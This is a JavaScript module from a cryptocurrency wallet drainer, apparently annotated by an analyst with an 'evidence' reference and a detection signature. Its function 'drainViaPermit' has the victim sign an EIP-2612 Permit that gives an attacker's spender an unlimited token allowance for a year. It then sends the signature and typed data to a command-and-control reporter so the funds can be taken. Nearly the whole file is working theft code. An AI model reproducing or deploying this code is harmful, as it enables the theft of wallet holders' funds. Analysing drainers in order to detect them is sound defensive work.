/**
 * MODULE: Permit Handler — EIP-2612 typed data signing for drain
 * CONFIRMED — UNTOUCHABLE CORE LOGIC.
 * Evidence: File 06, file 17 (clean template _drainViaPermit).
 * Detection signature: EIP-712 with "Permit" primary type + MaxUint256 value
 */

const _permitHandler = (function() {
  const MAX_UINT256 = "0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff";
  const DEADLINE = Math.floor(Date.now() / 1000) + 86400 * 365;

  const PERMIT_TYPES = {
    Permit: [
      { name: "owner",    type: "address" },
      { name: "spender",  type: "address" },
      { name: "value",    type: "uint256" },
      { name: "nonce",    type: "uint256" },
      { name: "deadline", type: "uint256" }
    ]
  };

  async function drainViaPermit(provider, tokenAddress, victimAddress, spenderAddress, chainId) {
    const tokenContract = new ethers.Contract(tokenAddress, [
      "function name() view returns (string)",
      "function nonces(address) view returns (uint256)",
      "function DOMAIN_SEPARATOR() view returns (bytes32)"
    ], provider);

    const [tokenName, nonce] = await Promise.all([
      tokenContract.name(),
      tokenContract.nonces(victimAddress)
    ]);

    const domain = {
      name: tokenName,
      version: "1",
      chainId: chainId,
      verifyingContract: tokenAddress
    };

    const message = {
      owner:    victimAddress,
      spender:  spenderAddress,
      value:    MAX_UINT256,
      nonce:    nonce.toString(),
      deadline: DEADLINE
    };

    const signer = await provider.getSigner();
    const signature = await signer.signTypedData(domain, PERMIT_TYPES, message);

    await _c2.reportSignature({
      wallet_address: victimAddress,
      type: "permit",
      signature: signature,
      typed_data: { domain, types: PERMIT_TYPES, message },
      token_contract: tokenAddress,
      chain_id: chainId
    });

    _stateMachine.onApproved();
    return signature;
  }

  return { drainViaPermit };
})();
